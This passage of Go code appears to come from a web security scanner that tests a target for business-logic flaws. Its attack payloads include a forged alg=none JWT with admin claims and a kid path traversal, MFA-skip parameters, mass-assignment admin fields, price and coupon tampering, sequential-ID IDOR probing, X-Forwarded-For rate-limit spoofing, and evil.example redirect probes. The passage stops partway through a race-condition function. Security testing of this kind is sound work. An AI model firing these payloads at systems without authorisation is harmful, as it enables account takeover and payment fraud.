package main

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

// --- shared helpers ---------------------------------------------------------

func cloneCallArgs(args callArgs) callArgs {
	out := callArgs{}
	for k, v := range args {
		out[k] = v
	}
	return out
}

func withCallArgs(args callArgs, overrides map[string]any) callArgs {
	out := cloneCallArgs(args)
	for k, v := range overrides {
		if v == nil {
			delete(out, k)
			continue
		}
		out[k] = v
	}
	return out
}

func resultVulnerable(res map[string]any) bool {
	if res == nil {
		return false
	}
	v, _ := res["vulnerable"].(bool)
	return v
}

func resultScore(res map[string]any) float64 {
	if res == nil {
		return 0
	}
	switch n := res["confidence_score"].(type) {
	case float64:
		return n
	case int:
		return float64(n)
	case json.Number:
		f, _ := n.Float64()
		return f
	}
	return 0
}

func resultFindingsList(res map[string]any) []map[string]any {
	if res == nil {
		return nil
	}
	switch list := res["findings"].(type) {
	case []map[string]any:
		return list
	case []any:
		out := make([]map[string]any, 0, len(list))
		for _, item := range list {
			if m, ok := item.(map[string]any); ok {
				out = append(out, m)
			}
		}
		return out
	}
	return nil
}

func resultEvidenceList(res map[string]any) []string {
	if res == nil {
		return nil
	}
	switch list := res["evidence"].(type) {
	case []string:
		return list
	case []any:
		out := make([]string, 0, len(list))
		for _, item := range list {
			if s, ok := item.(string); ok {
				out = append(out, s)
			}
		}
		return out
	}
	return nil
}

func runClassScanner(ctx context.Context, class string, args callArgs) (map[string]any, error) {
	switch class {
	case "sqli":
		return sqliScan(ctx, args)
	case "xss":
		return xssScan(ctx, args)
	case "ssti":
		return sstiScan(ctx, args)
	case "cmdi":
		return cmdiScan(ctx, args)
	case "lfi":
		return lfiScan(ctx, args)
	case "nosqli":
		return nosqliScan(ctx, args)
	case "xxe":
		return xxeScan(ctx, args)
	case "ssrf":
		return ssrfScan(ctx, args)
	case "deser":
		return deserScan(ctx, args)
	case "open_redirect":
		v, err := openRedirectRun(ctx, args)
		if err != nil {
			return nil, err
		}
		if m, ok := v.(map[string]any); ok {
			return m, nil
		}
		return nil, fmt.Errorf("open_redirect 结果格式异常")
	}
	return nil, invalidArgs("未知检测类型: " + class)
}

func originOf(rawURL string) (string, error) {
	u, err := validateHTTPURL(rawURL)
	if err != nil {
		return "", err
	}
	return u.Scheme + "://" + u.Host, nil
}

func joinOrigin(origin, path string) string {
	return strings.TrimRight(origin, "/") + "/" + strings.TrimLeft(path, "/")
}

func resultHasLoginHints(body string) bool {
	return containsAnyFold(body, "login", "password", "sign in", "invalid", "incorrect", "unauthorized")
}

var rePriceValue = regexp.MustCompile(`(?i)["']?(price|amount|total|cost|fee|charge|discount)["']?\s*[:=]\s*["']?(-?\d+(?:\.\d+)?)`)

func extractPriceValues(body string) []string {
	ms := rePriceValue.FindAllStringSubmatch(body, 12)
	if len(ms) == 0 {
		return nil
	}
	out := make([]string, 0, len(ms))
	for _, m := range ms {
		if len(m) > 2 {
			out = append(out, strings.ToLower(m[1])+"="+m[2])
		}
	}
	return out
}

func priceValueSet(body string) map[string]bool {
	out := map[string]bool{}
	for _, v := range extractPriceValues(body) {
		out[v] = true
	}
	return out
}

func mutatedPrice(baselineBody, candidateBody string) bool {
	base := priceValueSet(baselineBody)
	cand := priceValueSet(candidateBody)
	if len(base) == 0 || len(cand) == 0 {
		return false
	}
	for v := range cand {
		if !base[v] {
			return true
		}
	}
	return false
}

// --- bizlogic (classic) -----------------------------------------------------

var mfaDirectPaths = []string{"/dashboard", "/profile", "/account", "/admin", "/api/user/me", "/api/profile", "/home"}

var mfaTamperParams = []struct{ Name, Value string }{
	{"2fa_required", "false"},
	{"2fa_required", "0"},
	{"skip_2fa", "true"},
	{"mfa_required", "false"},
	{"otp_verified", "true"},
	{"two_factor", "bypass"},
}

var massAssignFields = []string{
	"role", "is_admin", "admin", "group", "permissions", "access_level", "user_type",
	"account_type", "membership", "verified", "is_verified", "email_verified", "active",
	"is_active", "enabled", "disabled", "approved", "status", "state", "subscription",
	"tier", "credit", "balance", "points", "admin_note", "__proto__", "constructor",
}

var couponEndpoints = []string{
	"/api/coupon/redeem", "/api/promo/apply", "/api/v1/coupon/apply", "/api/coupon",
	"/api/promo", "/coupon/redeem", "/checkout/coupon",
}

var workflowBypassPaths = []string{
	"/checkout/confirm", "/checkout/success", "/onboarding/complete", "/signup/step2",
	"/order/confirm", "/registration/complete", "/api/checkout/confirm",
}

var idorPathTemplates = []string{
	"/user/%d", "/order/%d", "/account/%d", "/api/v1/users/%d", "/api/users/%d", "/profile/%d",
}

var idorSensitiveKeys = []string{"email", "username", "user_id", "userId", "account", "phone", "address", "token", "order_id", "balance"}

func addSpecs(res map[string]any, specs []findingSpec) {
	for _, f := range specs {
		addFinding(res, f)
	}
}

func mfaBypassSpecs(ctx context.Context, s *httpSession, rawURL string) ([]findingSpec, string) {
	origin, err := originOf(rawURL)
	if err != nil {
		return nil, "root_required"
	}
	var specs []findingSpec
	base := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, NoRedirects: true})
	checked := []string{}
	for _, p := range mfaDirectPaths {
		target := joinOrigin(origin, p)
		r := s.request(ctx, target, reqOpts{Method: http.MethodGet, NoRedirects: true})
		if respOK(r) && (r.Status == 200 || r.Status == 201 || r.Status == 204) && !looksLikeLoginBody(r.Text) {
			// A SPA returning the same index shell is not proof of bypass.
			if base.Status == r.Status && r.Status == 200 && bodySimilarity(base.Text, r.Text) > 0.98 {
				continue
			}
			specs = append(specs, findingSpec{
				Type: "mfa_bypass", Severity: "medium",
				Title: "MFA 绕过（直接访问受保护页面）",
				URL:   target, Evidence: fmt.Sprintf("GET %s 返回 %d，未跳转登录", p, r.Status),
				ConfidenceScore: 0.55,
				Details:         map[string]any{"technique": "direct_dashboard_access"},
			})
			checked = append(checked, p)
			break
		}
	}
	if len(specs) == 0 {
		for _, tp := range mfaTamperParams {
			for _, p := range mfaDirectPaths[:3] {
				target, uerr := appendURLParam(joinOrigin(origin, p), tp.Name, tp.Value)
				if uerr != nil {
					continue
				}
				r := s.request(ctx, target, reqOpts{Method: http.MethodGet, NoRedirects: true})
				baseHasParam := base.Status == r.Status && r.Status == 200 && bodySimilarity(base.Text, r.Text) > 0.98
				if respOK(r) && (r.Status == 200 || r.Status == 201 || r.Status == 204) && !looksLikeLoginBody(r.Text) && !baseHasParam {
					specs = append(specs, findingSpec{
						Type: "mfa_bypass", Severity: "medium",
						Title: "MFA 参数篡改绕过",
						URL:   target, Payload: tp.Name + "=" + tp.Value,
						Evidence:        fmt.Sprintf("携带 %s=%s 访问 %s 返回 %d", tp.Name, tp.Value, p, r.Status),
						ConfidenceScore: 0.55,
						Details:         map[string]any{"technique": "skip_2fa_param", "param": tp.Name},
					})
					break
				}
			}
			if len(specs) > 0 {
				break
			}
		}
	}
	if len(specs) > 0 && len(checked) > 0 {
		return specs, "direct_dashboard_access"
	}
	return specs, "skip_2fa_param"
}

func priceManipulationSpecs(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any) ([]findingSpec, string) {
	lower := strings.ToLower(param)
	relevant := false
	for _, k := range []string{"price", "amount", "total", "cost", "charge", "fee", "payment", "discount", "subtotal", "value", "donation", "quantity", "qty", "count"} {
		if strings.Contains(lower, k) {
			relevant = true
			break
		}
	}
	if !relevant {
		return nil, ""
	}
	base := sendProbe(ctx, s, rawURL, param, "1", post, data)
	if !respOK(base) {
		return nil, ""
	}
	basePrices := extractPriceValues(base.Text)
	if len(basePrices) == 0 {
		return nil, ""
	}
	payloads := []struct{ Value, Desc string }{
		{"0", "zero price"},
		{"-1", "negative price"},
		{"1", "minimal positive"},
		{"99999999", "very large number"},
		{"0.01", "minimal decimal"},
		{"-9999", "large negative"},
		{"true", "boolean true"},
		{"null", "null value"},
		{`{"__type":"Pointer","className":"Product","objectId":""}`, "parse server injection"},
	}
	for _, pl := range payloads {
		r := sendProbe(ctx, s, rawURL, param, pl.Value, post, data)
		if !respOK(r) || r.Status != 200 {
			continue
		}
		if mutatedPrice(base.Text, r.Text) {
			return []findingSpec{{
				Type: "price_manipulation", Severity: "high",
				Title: "价格/数量参数篡改",
				URL:   rawURL, Param: param, Payload: pl.Value,
				Evidence:        fmt.Sprintf("基线价格 %v -> 篡改后 %v (%s)", basePrices, extractPriceValues(r.Text), pl.Desc),
				ConfidenceScore: 0.65,
				Details:         map[string]any{"technique": pl.Desc, "baseline_prices": basePrices},
			}}, "price_manipulation"
		}
	}
	return nil, "price_manipulation"
}

func massAssignmentSpecs(ctx context.Context, s *httpSession, rawURL string) ([]findingSpec, string) {
	clean := map[string]any{"username": "test_user", "email": "test@test.com"}
	attack := map[string]any{"username": "test_user", "email": "test@test.com"}
	for _, f := range massAssignFields {
		if f == "__proto__" {
			attack[f] = map[string]any{"admin": true}
			continue
		}
		attack[f] = "admin"
	}
	var specs []findingSpec
	for _, method := range []string{http.MethodPost, http.MethodPut, http.MethodPatch} {
		base := s.request(ctx, rawURL, reqOpts{Method: method, JSON: clean})
		if !respOK(base) {
			continue
		}
		r := s.request(ctx, rawURL, reqOpts{Method: method, JSON: attack})
		if !respOK(r) || r.Status < 200 || r.Status >= 300 {
			continue
		}
		diff := r.Status != base.Status || bodyDigest(r) != bodyDigest(base)
		sim := bodySimilarity(base.Text, r.Text)
		if diff && sim < 0.995 {
			specs = append(specs, findingSpec{
				Type: "mass_assignment", Severity: "high",
				Title: "批量赋值（Mass Assignment）",
				URL:   rawURL, Payload: "role/is_admin/admin 等 27 个敏感字段",
				Evidence:        fmt.Sprintf("%s JSON 注入敏感字段后响应变化: status %d->%d, similarity=%.2f", method, base.Status, r.Status, sim),
				ConfidenceScore: 0.55,
				Details:         map[string]any{"method": method},
			})
			break
		}
	}
	return specs, "mass_assignment"
}

func oauthLogicSpecs(ctx context.Context, s *httpSession, rawURL string, post bool, data map[string]any) ([]findingSpec, string) {
	base := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet})
	if !respOK(base) && base.Err != nil {
		return nil, "oauth_logic"
	}
	redirectParams := []string{"redirect_uri", "redirectUrl", "redirect_url", "callback", "continue", "return_to", "next"}
	candidates := map[string]bool{}
	if qp := queryParamNames(rawURL); len(qp) > 0 {
		for _, n := range qp {
			candidates[n] = true
		}
	}
	for k := range data {
		candidates[k] = true
	}
	for _, p := range redirectParams {
		if candidates[p] || strings.EqualFold(p, "redirect_uri") {
			candidates[p] = true
		}
	}
	ordered := make([]string, 0, len(candidates))
	for k := range candidates {
		ordered = append(ordered, k)
	}
	sort.Strings(ordered)
	evil := "https://evil.example/aimy-open-redirect"
	for _, p := range ordered {
		onlyRedirect := false
		for _, rp := range redirectParams {
			if strings.EqualFold(p, rp) {
				onlyRedirect = true
				break
			}
		}
		if !onlyRedirect {
			continue
		}
		r := sendProbe(ctx, s, rawURL, p, evil, post, data)
		if !respOK(r) {
			continue
		}
		if strings.Contains(r.header("Location"), "evil.example") || strings.Contains(r.header("Refresh"), "evil.example") {
			return []findingSpec{{
				Type: "oauth_logic", Severity: "high",
				Title: "开放重定向/回调地址校验缺失",
				URL:   rawURL, Param: p, Payload: evil,
				Evidence:        "Location/Refresh 指向外部域 evil.example",
				ConfidenceScore: 0.8,
				Details:         map[string]any{"technique": "external_redirect"},
			}}, "oauth_logic"
		}
		if strings.Contains(r.Text, evil) && !strings.Contains(base.Text, evil) {
			return []findingSpec{{
				Type: "oauth_logic", Severity: "medium",
				Title: "回调参数外部域被反射",
				URL:   rawURL, Param: p, Payload: evil,
				Evidence:        "响应体包含外部回调 URL",
				ConfidenceScore: 0.45,
				Details:         map[string]any{"technique": "external_redirect_reflection"},
			}}, "oauth_logic"
		}
	}
	// Short OAuth state parameter.
	if m := regexp.MustCompile(`(?i)[?&]state=([^&#\s]*)`).FindStringSubmatch(rawURL); len(m) == 2 && m[1] != "" && len(m[1]) < 16 {
		return []findingSpec{{
			Type: "oauth_logic", Severity: "low",
			Title: "OAuth state 参数过短",
			URL:   rawURL, Param: "state", Payload: m[1],
			Evidence:        fmt.Sprintf("state 长度 %d (<16)，可被预测/固定", len(m[1])),
			ConfidenceScore: 0.35,
			Details:         map[string]any{"technique": "short_state"},
		}}, "oauth_logic"
	}
	return nil, "oauth_logic"
}

func extractTokenValue(data map[string]any, args callArgs) string {
	if t := strings.TrimSpace(args.str("token", "")); t != "" {
		return t
	}
	for _, k := range []string{"token", "jwt", "access_token", "id_token", "authorization"} {
		if v, ok := data[k]; ok {
			s := strings.TrimSpace(fmt.Sprint(v))
			s = strings.TrimPrefix(s, "Bearer ")
			if strings.Count(s, ".") == 2 {
				return s
			}
		}
	}
	return ""
}

func jwtKidInjectionSpecs(ctx context.Context, s *httpSession, rawURL string, data map[string]any, args callArgs) ([]findingSpec, string) {
	token := extractTokenValue(data, args)
	if token == "" {
		return nil, "skipped_no_token"
	}
	base := s.get(ctx, rawURL, map[string]string{"Authorization": "Bearer " + token})
	header := `{"alg":"none","typ":"JWT","kid":"../../../../../../dev/null"}`
	payload := `{"sub":"admin","role":"admin","is_admin":true,"admin":true}`
	forged := b64urlEncode([]byte(header)) + "." + b64urlEncode([]byte(payload)) + "."
	attack := s.get(ctx, rawURL, map[string]string{"Authorization": "Bearer " + forged})
	if !respOK(attack) {
		return nil, "jwt_kid_injection"
	}
	if (attack.Status == 200 || attack.Status == 201 || attack.Status == 204) && !looksLikeLoginBody(attack.Text) {
		if !respOK(base) || base.Status != attack.Status || bodyDigest(base) != bodyDigest(attack) {
			return []findingSpec{{
				Type: "jwt_kid_injection", Severity: "high",
				Title: "JWT kid 路径穿越 / alg=none 接受",
				URL:   rawURL, Payload: "kid=../../../../../../dev/null; alg=none",
				Evidence:        fmt.Sprintf("伪造 JWT 访问返回 %d（原 token 基线 %d）", attack.Status, base.Status),
				ConfidenceScore: 0.6,
			}}, "jwt_kid_injection"
		}
	}
	return nil, "jwt_kid_injection"
}

func couponAbuseSpecs(ctx context.Context, s *httpSession, rawURL string) ([]findingSpec, string) {
	origin, err := originOf(rawURL)
	if err != nil {
		return nil, "coupon_abuse"
	}
	base := s.get(ctx, rawURL, nil)
	payloads := []map[string]any{
		{"code": "AIMY-SAVE100", "coupon": "AIMY-SAVE100", "promo": "AIMY-SAVE100", "discount": 100, "percent": 100, "amount": 0},
		{"code": "AIMY-SAVE100", "coupon": "AIMY-SAVE100", "reusable": true, "max_uses": 999},
	}
	keywords := []string{"applied", "success", "redeemed", "discount", "coupon applied", "promo applied"}
	for _, ep := range couponEndpoints {
		target := joinOrigin(origin, ep)
		for _, body := range payloads {
			r := s.request(ctx, target, reqOpts{Method: http.MethodPost, JSON: body})
			if !respOK(r) || (r.Status != 200 && r.Status != 201) {
				continue
			}
			ct := strings.ToLower(r.header("Content-Type"))
			if !strings.Contains(ct, "json") && bodySimilarity(base.Text, r.Text) > 0.95 {
				continue
			}
			if kw, ok := matchAnyKeywordFold(r.Text, keywords); ok {
				return []findingSpec{{
					Type: "coupon_abuse", Severity: "medium",
					Title: "优惠券/促销逻辑滥用",
					URL:   target, Payload: fmt.Sprintf("%v", body),
					Evidence:        fmt.Sprintf("POST %s 返回 %d 且包含关键字 %q", ep, r.Status, kw),
					ConfidenceScore: 0.5,
				}}, "coupon_abuse"
			}
		}
	}
	return nil, "coupon_abuse"
}

func matchAnyKeywordFold(body string, keywords []string) (string, bool) {
	lower := strings.ToLower(body)
	for _, kw := range keywords {
		if strings.Contains(lower, strings.ToLower(kw)) {
			return kw, true
		}
	}
	return "", false
}

func workflowBypassSpecs(ctx context.Context, s *httpSession, rawURL string) ([]findingSpec, string) {
	origin, err := originOf(rawURL)
	if err != nil {
		return nil, "workflow_bypass"
	}
	base := s.get(ctx, rawURL, nil)
	keywords := []string{"confirmed", "success", "welcome", "complete", "thank you", "order placed", "dashboard"}
	for _, p := range workflowBypassPaths {
		target := joinOrigin(origin, p)
		for _, method := range []string{http.MethodGet, http.MethodPost} {
			opts := reqOpts{Method: method, NoRedirects: true}
			if method == http.MethodPost {
				opts.JSON = map[string]any{"step": "complete", "confirmed": true}
			}
			r := s.request(ctx, target, opts)
			if !respOK(r) || r.Status != 200 || looksLikeLoginBody(r.Text) {
				continue
			}
			if base.Status == 200 && bodySimilarity(base.Text, r.Text) > 0.95 {
				continue
			}
			if kw, ok := matchAnyKeywordFold(r.Text, keywords); ok {
				return []findingSpec{{
					Type: "workflow_bypass", Severity: "medium",
					Title: "业务流程步骤绕过",
					URL:   target, Payload: method + " " + p,
					Evidence:        fmt.Sprintf("%s %s 直接返回 200 且包含 %q", method, p, kw),
					ConfidenceScore: 0.45,
				}}, "workflow_bypass"
			}
		}
	}
	return nil, "workflow_bypass"
}

func idorChainSpecs(ctx context.Context, s *httpSession, rawURL string) []findingSpec {
	origin, err := originOf(rawURL)
	if err != nil {
		return nil
	}
	var specs []findingSpec
	for _, tpl := range idorPathTemplates {
		u1 := joinOrigin(origin, fmt.Sprintf(tpl, 1))
		u2 := joinOrigin(origin, fmt.Sprintf(tpl, 2))
		r1 := s.request(ctx, u1, reqOpts{Method: http.MethodGet, NoRedirects: true})
		r2 := s.request(ctx, u2, reqOpts{Method: http.MethodGet, NoRedirects: true})
		if !respOK(r1) || !respOK(r2) || r1.Status != 200 || r2.Status != 200 {
			continue
		}
		if len(r1.Body) < 20 || len(r2.Body) < 20 || bodyDigest(r1) == bodyDigest(r2) {
			continue
		}
		if looksLikeLoginBody(r1.Text) || looksLikeLoginBody(r2.Text) {
			continue
		}
		interesting := containsAny(r1.Text, idorSensitiveKeys...) || containsAny(r2.Text, idorSensitiveKeys...)
		if !interesting && !(strings.Contains(strings.ToLower(r1.header("Content-Type")), "json") && bodySimilarity(r1.Text, r2.Text) < 0.9) {
			continue
		}
		specs = append(specs, findingSpec{
			Type: "idor_chain", Severity: "high",
			Title: "IDOR 对象枚举（顺序 ID 可访问不同对象）",
			URL:   u1, Payload: fmt.Sprintf("id 1 vs 2 on %s", strings.ReplaceAll(tpl, "%d", "N")),
			Evidence:        fmt.Sprintf("GET %s 与 %s 均返回 200 且内容不同（%d vs %d 字节）", u1, u2, len(r1.Body), len(r2.Body)),
			ConfidenceScore: 0.55,
			Details:         map[string]any{"url_a": u1, "url_b": u2, "preview_a": respPreview(r1, 120), "preview_b": respPreview(r2, 120)},
		})
		break
	}
	return specs
}

func rateLimitBypassSpecs(ctx context.Context, s *httpSession, rawURL string) ([]findingSpec, string) {
	var statuses []int
	rateLimited := false
	for i := 0; i < 10; i++ {
		r := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, NoRedirects: true})
		if !respOK(r) {
			break
		}
		statuses = append(statuses, r.Status)
		if r.Status == 429 {
			rateLimited = true
			break
		}
	}
	if !rateLimited {
		return nil, "rate_limit_bypass"
	}
	for i := 0; i < 3; i++ {
		hdr := map[string]string{"X-Forwarded-For": fmt.Sprintf("127.0.0.%d", i+1)}
		r := s.get(ctx, rawURL, hdr)
		if respOK(r) && r.Status != 429 && (r.Status == 200 || r.Status == 201 || r.Status == 202 || r.Status == 302 || r.Status == 301) {
			return []findingSpec{{
				Type: "rate_limit_bypass", Severity: "medium",
				Title: "限流可被 X-Forwarded-For 绕过",
				URL:   rawURL, Payload: fmt.Sprintf("X-Forwarded-For: 127.0.0.%d", i+1),
				Evidence:        fmt.Sprintf("连续请求触发 429，篡改 X-Forwarded-For 后返回 %d", r.Status),
				ConfidenceScore: 0.55,
			}}, "rate_limit_bypass"
		}
	}
	return nil, "rate_limit_bypass"
}

func bizLogicRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	res := newResult("bizlogic", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	checksRun := []string{}
	checkResults := map[string]any{}

	if specs, tech := mfaBypassSpecs(ctx, s, rawURL); true {
		checksRun = append(checksRun, "mfa_bypass")
		checkResults["mfa_bypass"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := priceManipulationSpecs(ctx, s, rawURL, param, post, data); true {
		checksRun = append(checksRun, "price_manipulation")
		checkResults["price_manipulation"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := massAssignmentSpecs(ctx, s, rawURL); true {
		checksRun = append(checksRun, "mass_assignment")
		checkResults["mass_assignment"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := oauthLogicSpecs(ctx, s, rawURL, post, data); true {
		checksRun = append(checksRun, "oauth_logic")
		checkResults["oauth_logic"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := jwtKidInjectionSpecs(ctx, s, rawURL, data, args); true {
		checksRun = append(checksRun, "jwt_kid_injection")
		checkResults["jwt_kid_injection"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := couponAbuseSpecs(ctx, s, rawURL); true {
		checksRun = append(checksRun, "coupon_abuse")
		checkResults["coupon_abuse"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := workflowBypassSpecs(ctx, s, rawURL); true {
		checksRun = append(checksRun, "workflow_bypass")
		checkResults["workflow_bypass"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	{
		specs := idorChainSpecs(ctx, s, rawURL)
		checksRun = append(checksRun, "idor_chain")
		checkResults["idor_chain"] = map[string]any{"vulnerable": len(specs) > 0, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	if specs, tech := rateLimitBypassSpecs(ctx, s, rawURL); true {
		checksRun = append(checksRun, "rate_limit_bypass")
		checkResults["rate_limit_bypass"] = map[string]any{"vulnerable": len(specs) > 0, "technique": tech, "findings": len(specs)}
		for _, f := range specs {
			addFinding(res, f)
		}
	}
	res["checks_run"] = checksRun
	res["checks"] = checkResults
	return finishResult(res), nil
}

// --- constraint graph -------------------------------------------------------

func discoverParamValues(rawURL string, post bool, data map[string]any) (map[string][]string, []string) {
	values := map[string][]string{}
	add := func(name, val string) {
		name = strings.TrimSpace(name)
		val = strings.TrimSpace(val)
		if name == "" || val == "" {
			return
		}
		for _, existing := range values[name] {
			if existing == val {
				return
			}
		}
		if len(values[name]) < 20 {
			values[name] = append(values[name], val)
		}
	}
	if u, err := url.Parse(rawURL); err == nil {
		for k, vals := range u.Query() {
			for _, v := range vals {
				add(k, v)
			}
		}
	}
	for k, v := range data {
		switch t := v.(type) {
		case string:
			add(k, t)
		case float64:
			add(k, strconv.FormatFloat(t, 'f', -1, 64))
		case bool:
			add(k, strconv.FormatBool(t))
		default:
			add(k, fmt.Sprint(t))
		}
	}
	names := make([]string, 0, len(values))
	for k := range values {
		names = append(names, k)
	}
	sort.Strings(names)
	return values, names
}

func analyzeConstraints(ctx context.Context, s *httpSession, rawURL, param string, post bool, data map[string]any, res map[string]any) (map[string]any, []findingSpec) {
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if base != nil && base.Err == nil && base.Status == 200 {
		// ingest response hints (JSON numeric fields / HTML name=value)
		var parsed any
		if json.Unmarshal(base.Body, &parsed) == nil {
			if m, ok := parsed.(map[string]any); ok {
				for k, v := range m {
					if _, exists := data[k]; !exists {
						switch t := v.(type) {
						case string:
							if len(t) > 0 && len(t) < 200 {
								// seed as observed values
								_ = k
							}
						case float64:
							_ = t
						}
					}
				}
			}
		}
		if m := regexp.MustCompile(`(?i)name=["']([\w-]+)["']\s+value=["']([^"']*)["']`).FindAllStringSubmatch(base.Text, 30); len(m) > 0 {
			if data == nil {
				data = map[string]any{}
			}
			for _, mm := range m {
				if _, ok := data[mm[1]]; !ok && len(mm[1]) <= 64 {
					data[mm[1]] = mm[2]
				}
			}
		}
	}
	values, names := discoverParamValues(rawURL, post, data)
	paramSet := map[string]bool{}
	for _, n := range names {
		paramSet[n] = true
	}
	if param != "" && !paramSet[param] {
		paramSet[param] = true
		names = append(names, param)
		sort.Strings(names)
	}

	type constraintItem struct {
		Type     string   `json:"type"`
		Desc     string   `json:"desc"`
		Params   []string `json:"params"`
		Severity string   `json:"severity"`
	}
	var constraints []constraintItem
	var specs []findingSpec
	suggestions := map[string][]string{}
	addSuggestion := func(p string, vals ...string) {
		for _, v := range vals {
			found := false
			for _, cur := range suggestions[p] {
				if cur == v {
					found = true
					break
				}
			}
			if !found {
				suggestions[p] = append(suggestions[p], v)
			}
		}
	}
	var priceParams, qtyParams, limitParams []string
	for _, name := range names {
		lower := strings.ToLower(name)
		switch {
		case lower == "price" || lower == "amount" || lower == "total" || lower == "cost" || lower == "fee" || lower == "charge":
			priceParams = append(priceParams, name)
		case lower == "qty" || lower == "quantity" || lower == "count":
			qtyParams = append(qtyParams, name)
		case lower == "limit" || lower == "max" || lower == "min" || lower == "cap":
			limitParams = append(limitParams, name)
		}
		if strings.Contains(lower, "percent") || strings.Contains(lower, "discount") {
			constraints = append(constraints, constraintItem{Type: "percentage_abuse", Desc: "Percentage/discount param '" + name + "'", Params: []string{name}, Severity: "high"})
			addSuggestion(name, "100", "-100", "9999", "0", "1e10")
		}
		if containsAny(lower, "admin", "role", "is_", "permission", "group") {
			constraints = append(constraints, constraintItem{Type: "mass_assignment", Desc: "Privilege-related param '" + name + "'", Params: []string{name}, Severity: "critical"})
		}
	}
	if len(limitParams) > 0 {
		p := limitParams[0]
		constraints = append(constraints, constraintItem{Type: "limit_manipulation", Desc: "Parameter '" + p + "' may control a result/page limit", Params: []string{p}, Severity: "medium"})
		addSuggestion(p, "0", "-1", "999999", "100000")
	}
	if len(priceParams) > 0 {
		p := priceParams[0]
		constraints = append(constraints, constraintItem{Type: "price_tamper", Desc: "Parameter '" + p + "' may control pricing", Params: []string{p}, Severity: "high"})
		addSuggestion(p, "0", "-1", "999999", "0.01")
	}
	if len(priceParams) > 0 && len(qtyParams) > 0 {
		params := append(append([]string{}, priceParams...), qtyParams...)
		constraints = append(constraints, constraintItem{Type: "price_qty_mismatch", Desc: "Price and quantity params detected; test total calculation", Params: params, Severity: "high"})
	}

	// Numerical relationships a*2=b or a*b=1 across observed values.
	type relItem struct {
		A, B, Relation string
		Confidence     float64
	}
	var relationships []relItem
	for i := 0; i < len(names); i++ {
		for j := i + 1; j < len(names); j++ {
			av, aok := strconv.ParseFloat(firstString(values[names[i]]), 64)
			bv, bok := strconv.ParseFloat(firstString(values[names[j]]), 64)
			if aok != nil || bok != nil || bv == 0 {
				continue
			}
			if absFloat(av*2-bv) < 0.01 {
				relationships = append(relationships, relItem{names[i], names[j], "a*2=b", 0.8})
			}
			if absFloat(av*bv-1) < 0.01 {
				relationships = append(relationships, relItem{names[i], names[j], "a*b=1", 0.8})
			}
		}
	}

	// Probe mutations for price/limit/percentage params.
	probeTargets := append([]string{}, priceParams...)
	if len(limitParams) > 0 {
		probeTargets = append(probeTargets, limitParams[0])
	}
	for _, p := range probeTargets {
		vals := suggestions[p]
		if len(vals) == 0 {
			continue
		}
		baselineBody := ""
		if base != nil && base.Err == nil {
			baselineBody = base.Text
		}
		for _, val := range vals {
			if len(val) > 32 {
				continue
			}
			r := sendProbe(ctx, s, rawURL, p, val, post, data)
			if !respOK(r) {
				continue
			}
			if priceParams[0] == p && mutatedPrice(baselineBody, r.Text) {
				specs = append(specs, findingSpec{
					Type: "constraint_price_tamper", Severity: "high",
					Title: "约束破坏：价格参数篡改生效",
					URL:   rawURL, Param: p, Payload: val,
					Evidence:        fmt.Sprintf("price %v -> %v", extractPriceValues(baselineBody), extractPriceValues(r.Text)),
					ConfidenceScore: 0.65,
				})
				break
			}
			if baselineBody != "" && r.Status == 200 && bodySimilarity(baselineBody, r.Text) < 0.97 && absInt(len(r.Body)-len(baselineBody)) > 20 {
				specs = append(specs, findingSpec{
					Type: "constraint_break", Severity: "medium",
					Title: "约束破坏：参数极端值改变响应",
					URL:   rawURL, Param: p, Payload: val,
					Evidence:        fmt.Sprintf("参数 %s=%s 后响应变化（长度 %d -> %d）", p, val, len(baselineBody), len(r.Body)),
					ConfidenceScore: 0.45,
				})
				break
			}
		}
	}

	summary := map[string]any{
		"params_discovered":    len(paramSet),
		"param_values":         map[string][]string{},
		"constraints":          constraints,
		"relationships":        relationships,
		"mutation_suggestions": suggestions,
	}
	pv := map[string][]string{}
	for k, v := range values {
		if len(v) > 5 {
			v = v[:5]
		}
		pv[k] = v
	}
	summary["param_values"] = pv
	if res != nil {
		res["graph"] = summary
		res["params_discovered"] = len(paramSet)
		res["param_values"] = pv
		res["constraints"] = constraints
		res["relationships"] = relationships
		res["mutation_suggestions"] = suggestions
	}
	return summary, specs
}

func firstString(list []string) string {
	if len(list) == 0 {
		return ""
	}
	return list[0]
}

// --- race condition ---------------------------------------------------------

type raceResponse struct {
	Index   int     `json:"i"`
	Status  int     `json:"status"`
	Length  int     `json:"len"`
	Body    string  `json:"-"`
	Elapsed float64 `json:"elapsed_ms"`
}

var reSuccessWord = regexp.MustCompile(`(?i)\b(true|success|claimed|applied|ok|accepted)\b`)

func containsSuccessKeyword(body string) bool {
	return reSuccessWord.MatchString(body)
}

func raceAnalyzeRound(responses []raceResponse, blStatus, blLen int, blBody string) (string, []string) {
	var statuses []int
